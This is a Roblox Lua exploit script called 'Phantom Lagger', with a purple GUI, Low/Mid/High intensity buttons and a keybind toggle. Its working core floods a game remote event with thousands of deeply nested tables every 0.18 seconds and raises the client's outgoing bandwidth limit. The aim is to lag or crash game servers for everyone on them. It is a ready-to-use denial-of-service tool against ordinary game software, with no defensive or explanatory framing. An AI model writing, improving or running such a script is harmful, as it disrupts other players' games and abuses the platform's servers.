-- PHANTOM LAGGER

local Players         = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local TweenService    = game:GetService("TweenService")
local LocalPlayer     = Players.LocalPlayer

-- KILL HUB CORE
local NIVELES = { Low={poder=23}, Mid={poder=32}, High={poder=70} }
local nivelActual = "Low"
local laggerActive = false
local lagThread = nil

local function bomb(poder)
    local main, spam = {}, {{}}
    local z = spam[1]
    for i=1,25 do local t={} table.insert(z,t); z=t end
    local max = math.min(12000, poder*50)
    for i=1,max do table.insert(main,spam) end
    pcall(function() game:GetService("RobloxReplicatedStorage").SetPlayerBlockList:FireServer(main) end)
end

local function startLag()
    if lagThread then task.cancel(lagThread) end
    lagThread = task.spawn(function()
        while laggerActive do
            pcall(function() game:GetService("NetworkClient"):SetOutgoingKBPSLimit(80000) end)
            bomb(NIVELES[nivelActual].poder)
            task.wait(0.18)
        end
    end)
end

local function stopLag()
    if lagThread then task.cancel(lagThread); lagThread=nil end
end

-- THEME - Premium Purple & White & Black
local PURPLE_MAIN = Color3.fromRGB(180, 80, 255)
local PURPLE_LIGHT = Color3.fromRGB(220, 150, 255)
local PURPLE_DARK = Color3.fromRGB(80, 20, 160)
local PURPLE_DIM = Color3.fromRGB(50, 15, 100)
local PURPLE_GLOW = Color3.fromRGB(200, 120, 255)
local WHITE = Color3.fromRGB(255, 255, 255)
local WHITE_DIM = Color3.fromRGB(210, 210, 230)
local BLACK = Color3.fromRGB(6, 6, 12)
local BLACK2 = Color3.fromRGB(12, 12, 22)
local BLACK3 = Color3.fromRGB(18, 18, 30)
local GRAY = Color3.fromRGB(150, 150, 180)

local function getParent()
    if typeof(gethui)=="function" then local ok,r=pcall(gethui);if ok and r then return r end end
    local ok,cg=pcall(function() return game:GetService("CoreGui") end)
    if ok and cg then return cg end
    return LocalPlayer:WaitForChild("PlayerGui")
end
local function new(cls,props,parent)
    local obj=Instance.new(cls)
    for k,v in pairs(props or {}) do obj[k]=v end
    obj.Parent=parent; return obj
end
local function corner(obj,r) Instance.new("UICorner",obj).CornerRadius=UDim.new(0,r) end
local function mkStroke(obj,col,th) local s=Instance.new("UIStroke",obj);s.Color=col;s.Thickness=th;return s end
local function tw(obj,props,t) TweenService:Create(obj,TweenInfo.new(t or 0.2,Enum.EasingStyle.Quad,Enum.EasingDirection.Out),props):Play() end

local parent=getParent()
local old=parent:FindFirstChild("PhantomLagger"); if old then old:Destroy() end

local gui=new("ScreenGui",{Name="PhantomLagger",ResetOnSpawn=false,IgnoreGuiInset=true,ZIndexBehavior=Enum.ZIndexBehavior.Sibling},nil)
pcall(function() gui.Parent=parent end)
if not gui.Parent then gui.Parent=LocalPlayer:WaitForChild("PlayerGui") end

-- MAIN FRAME
local W,H=260,210
local main=new("Frame",{Name="Main",Size=UDim2.fromOffset(W,H),Position=UDim2.new(0.5,-W/2,0.5,-H/2),BackgroundColor3=BLACK,BorderSizePixel=0,ClipsDescendants=true,Active=true},gui)
corner(main,18)
local mainStroke=mkStroke(main,PURPLE_DIM,2)
task.spawn(function()
    local t=0
    while mainStroke and mainStroke.Parent do
        t=t+0.05
        mainStroke.Color = PURPLE_MAIN:lerp(PURPLE_GLOW, math.abs(math.sin(t*1.5))*0.6)
        mainStroke.Transparency = 0.1 + math.abs(math.sin(t*1.2))*0.3
        task.wait(0.04)
    end
end)

-- HEADER
local header=new("Frame",{Size=UDim2.new(1,0,0,42),BackgroundColor3=BLACK2,BorderSizePixel=0,ZIndex=2},main)
corner(header,18)
new("Frame",{Size=UDim2.new(1,0,0.5,0),Position=UDim2.new(0,0,0.5,0),BackgroundColor3=BLACK2,BorderSizePixel=0,ZIndex=2},header)

-- Header icon (crystal/phantom)
local icon=new("TextLabel",{Size=UDim2.fromOffset(24,24),Position=UDim2.fromOffset(12,9),BackgroundTransparency=1,Text="◆",TextColor3=PURPLE_MAIN,Font=Enum.Font.GothamBold,TextSize=18,ZIndex=3},header)
task.spawn(function()
    local t=0
    while icon and icon.Parent do
        t=t+0.05
        icon.TextColor3 = PURPLE_MAIN:lerp(PURPLE_LIGHT, math.abs(math.sin(t*2))*0.6)
        icon.TextSize = 18 + math.sin(t*2.5)*2
        task.wait(0.04)
    end
end)

-- Title with gradient effect
local title=new("TextLabel",{Size=UDim2.new(1,-50,1,0),Position=UDim2.fromOffset(40,0),BackgroundTransparency=1,Text="PHANTOM LAGGER",TextColor3=WHITE,Font=Enum.Font.GothamBold,TextSize=16,TextXAlignment=Enum.TextXAlignment.Left,ZIndex=3},header)
task.spawn(function()
    local t=0
    while title and title.Parent do
        t=t+0.05
        title.TextColor3 = WHITE:lerp(PURPLE_LIGHT, math.abs(math.sin(t*1.2))*0.3)
        task.wait(0.04)
    end
end)

-- Header underline with animated gradient
local underline=new("Frame",{Size=UDim2.new(1,-30,0,2),Position=UDim2.new(0,15,0,40),BackgroundColor3=PURPLE_MAIN,BorderSizePixel=0,ZIndex=2},main)
task.spawn(function()
    local t=0
    while underline and underline.Parent do
        t=t+0.05
        underline.BackgroundColor3 = PURPLE_MAIN:lerp(PURPLE_LIGHT, math.abs(math.sin(t*1.8))*0.6)
        underline.Size = UDim2.new(1 - math.abs(math.sin(t*1.3))*0.15, -30, 0, 2)
        task.wait(0.04)
    end
end)

-- KB ROW
local boundKey=Enum.KeyCode.V; local boundType="Keyboard"
local waitingForKey=false; local kbConn=nil
local GP_NAMES={[Enum.KeyCode.ButtonA]="A",[Enum.KeyCode.ButtonB]="B",[Enum.KeyCode.ButtonX]="X",[Enum.KeyCode.ButtonY]="Y",[Enum.KeyCode.ButtonR1]="RB",[Enum.KeyCode.ButtonR2]="RT",[Enum.KeyCode.ButtonL1]="LB",[Enum.KeyCode.ButtonL2]="LT",[Enum.KeyCode.DPadUp]="D↑",[Enum.KeyCode.DPadDown]="D↓",[Enum.KeyCode.DPadLeft]="D←",[Enum.KeyCode.DPadRight]="D→",[Enum.KeyCode.ButtonStart]="▶",[Enum.KeyCode.ButtonSelect]="◀",[Enum.KeyCode.ButtonR3]="R3",[Enum.KeyCode.ButtonL3]="L3"}
local function keyName(kc) return GP_NAMES[kc] or (kc~=Enum.KeyCode.Unknown and kc.Name or "?") end

local kbRow=new("Frame",{Size=UDim2.new(1,-30,0,30),Position=UDim2.fromOffset(15,50),BackgroundColor3=BLACK3,BorderSizePixel=0,ZIndex=3},main)
corner(kbRow,10); mkStroke(kbRow,PURPLE_DIM,1)
new("TextLabel",{Size=UDim2.fromOffset(30,30),Position=UDim2.fromOffset(12,0),BackgroundTransparency=1,Text="⌨ KEY",TextColor3=GRAY,Font=Enum.Font.GothamBold,TextSize=10,TextXAlignment=Enum.TextXAlignment.Left,ZIndex=4},kbRow)
local kbBtn=new("TextButton",{Size=UDim2.fromOffset(65,20),Position=UDim2.fromOffset(80,5),BackgroundColor3=BLACK,BorderSizePixel=0,AutoButtonColor=false,Text=keyName(boundKey),TextColor3=PURPLE_MAIN,Font=Enum.Font.GothamBold,TextSize=10,ZIndex=5},kbRow)
corner(kbBtn,7); local ks=mkStroke(kbBtn,GRAY,1)

local function stopListen(kc,ktype)
    waitingForKey=false; if kbConn then kbConn:Disconnect();kbConn=nil end
    tw(ks,{Color=GRAY}); kbBtn.TextColor3=PURPLE_MAIN
    if kc then boundKey=kc;boundType=ktype;kbBtn.Text=keyName(kc) else kbBtn.Text=keyName(boundKey) end
end
kbBtn.Activated:Connect(function()
    if waitingForKey then return end
    waitingForKey=true; kbBtn.Text="..."; kbBtn.TextColor3=PURPLE_LIGHT; tw(ks,{Color=PURPLE_GLOW})
    kbConn=UserInputService.InputBegan:Connect(function(inp)
        if not waitingForKey then return end
        if inp.UserInputType==Enum.UserInputType.Keyboard then
            if inp.KeyCode==Enum.KeyCode.Escape then stopListen(nil,nil);return end
            if inp.KeyCode~=Enum.KeyCode.Unknown then stopListen(inp.KeyCode,"Keyboard") end
        elseif inp.UserInputType==Enum.UserInputType.Gamepad1 then
            if inp.KeyCode~=Enum.KeyCode.Unknown then stopListen(inp.KeyCode,"Gamepad") end
        end
    end)
    task.delay(8,function() if waitingForKey then stopListen(nil,nil) end end)
end)

-- LEVEL BUTTONS - Premium style
local LEVELS={"Low","Mid","High"}
local LEVEL_COLORS={
    Low=Color3.fromRGB(80, 200, 255),    -- Cyan
    Mid=PURPLE_MAIN,                      -- Purple
    High=Color3.fromRGB(255, 80, 120)     -- Pink
}
local levelBtns={}
local btnW=64; local btnGap=8
local totalBtnW=#LEVELS*btnW+(#LEVELS-1)*btnGap
local startX=(W-totalBtnW)/2

local function refreshLevels()
    for _,lvl in ipairs(LEVELS) do
        local b=levelBtns[lvl]; if not b then continue end
        local on=lvl==nivelActual
        tw(b,{
            BackgroundColor3=on and LEVEL_COLORS[lvl] or BLACK3,
            TextColor3=on and BLACK or WHITE_DIM
        })
        if on then
            tw(b, {Size=UDim2.fromOffset(btnW+4, 28)})
        else
            tw(b, {Size=UDim2.fromOffset(btnW, 26)})
        end
    end
end

for i,lvl in ipairs(LEVELS) do
    local x=startX+(i-1)*(btnW+btnGap)
    local b=new("TextButton",{Size=UDim2.fromOffset(btnW,26),Position=UDim2.fromOffset(x,90),BackgroundColor3=BLACK3,BorderSizePixel=0,AutoButtonColor=false,Text=lvl,TextColor3=WHITE_DIM,Font=Enum.Font.GothamBold,TextSize=11,ZIndex=4},main)
    corner(b,10); mkStroke(b,PURPLE_DIM,1); levelBtns[lvl]=b
    b.Activated:Connect(function() nivelActual=lvl; refreshLevels(); if laggerActive then startLag() end end)
    -- Hover effect
    b.MouseEnter:Connect(function()
        if nivelActual ~= lvl then
            tw(b, {BackgroundColor3=Color3.fromRGB(30, 20, 50)})
        end
    end)
    b.MouseLeave:Connect(function()
        if nivelActual ~= lvl then
            tw(b, {BackgroundColor3=BLACK3})
        end
    end)
end
refreshLevels()

-- ACTIVATE BUTTON
local active=false
local activateBtn=new("TextButton",{Size=UDim2.new(1,-30,0,50),Position=UDim2.fromOffset(15,128),BackgroundColor3=BLACK3,BorderSizePixel=0,AutoButtonColor=false,Text="◆ ACTIVATE",TextColor3=PURPLE_MAIN,Font=Enum.Font.GothamBold,TextSize=15,ZIndex=3},main)
corner(activateBtn,12); local activateStroke=mkStroke(activateBtn,PURPLE_DIM,1.5)

local function setActive(state)
    active=state; laggerActive=state
    if state then
        tw(activateBtn,{BackgroundColor3=PURPLE_DARK}); 
        activateStroke.Color=PURPLE_GLOW
        activateBtn.Text="◆ DEACTIVATE"; 
        activateBtn.TextColor3=WHITE
        mainStroke.Color=PURPLE_GLOW
        -- Glow pulse on activate
        task.spawn(function()
            local t=0
            while active and activateBtn and activateBtn.Parent do
                t=t+0.05
                activateBtn.BackgroundColor3 = PURPLE_DARK:lerp(PURPLE_MAIN, math.abs(math.sin(t*2))*0.4)
                task.wait(0.04)
            end
        end)
        startLag()
    else
        tw(activateBtn,{BackgroundColor3=BLACK3}); 
        activateStroke.Color=PURPLE_DIM
        activateBtn.Text="◆ ACTIVATE"; 
        activateBtn.TextColor3=PURPLE_MAIN
        mainStroke.Color=PURPLE_DIM
        stopLag()
    end
end

activateBtn.Activated:Connect(function() setActive(not active) end)
activateBtn.MouseEnter:Connect(function() 
    if not active then
        tw(activateBtn,{BackgroundColor3=Color3.fromRGB(30, 20, 50)})
    end
end)
activateBtn.MouseLeave:Connect(function() 
    if not active then
        tw(activateBtn,{BackgroundColor3=BLACK3})
    end
end)

-- Status indicator dot
local statusDot = new("Frame",{Size=UDim2.fromOffset(10,10),Position=UDim2.fromOffset(W-35, 15),BackgroundColor3=PURPLE_DIM,BorderSizePixel=0,ZIndex=4},main)
corner(statusDot,5)
mkStroke(statusDot, WHITE_DIM, 0.5)
task.spawn(function()
    local t=0
    while statusDot and statusDot.Parent do
        t=t+0.05
        if active then
            statusDot.BackgroundColor3 = PURPLE_MAIN:lerp(PURPLE_LIGHT, math.abs(math.sin(t*3))*0.5)
            statusDot.Size = UDim2.fromOffset(10 + math.sin(t*2)*2, 10 + math.sin(t*2)*2)
        else
            statusDot.BackgroundColor3 = PURPLE_DIM
            statusDot.Size = UDim2.fromOffset(10, 10)
        end
        task.wait(0.04)
    end
end)

-- KEYBIND TOGGLE
UserInputService.InputBegan:Connect(function(inp,gpe)
    if waitingForKey then return end
    local isKB=inp.UserInputType==Enum.UserInputType.Keyboard
    local isGP=inp.UserInputType==Enum.UserInputType.Gamepad1
    if not isKB and not isGP then return end
    if isKB and gpe then return end
    if inp.KeyCode==Enum.KeyCode.Unknown then return end
    if ((boundType=="Keyboard" and isKB) or (boundType=="Gamepad" and isGP)) and inp.KeyCode==boundKey then
        setActive(not active)
    end
end)

-- DRAG
local dragging,dragStart,startPos=false,nil,nil
main.InputBegan:Connect(function(i)
    if i.UserInputType==Enum.UserInputType.MouseButton1 or i.UserInputType==Enum.UserInputType.Touch then
        dragging=true;dragStart=i.Position;startPos=main.Position
        i.Changed:Connect(function() if i.UserInputState==Enum.UserInputState.End then dragging=false end end)
    end
end)
UserInputService.InputChanged:Connect(function(i)
    if dragging and (i.UserInputType==Enum.UserInputType.MouseMovement or i.UserInputType==Enum.UserInputType.Touch) then
        local d=i.Position-dragStart
        main.Position=UDim2.new(startPos.X.Scale,startPos.X.Offset+d.X,startPos.Y.Scale,startPos.Y.Offset+d.Y)
    end
end)

setActive(false)
print("Phantom Lagger loaded - Premium Edition")
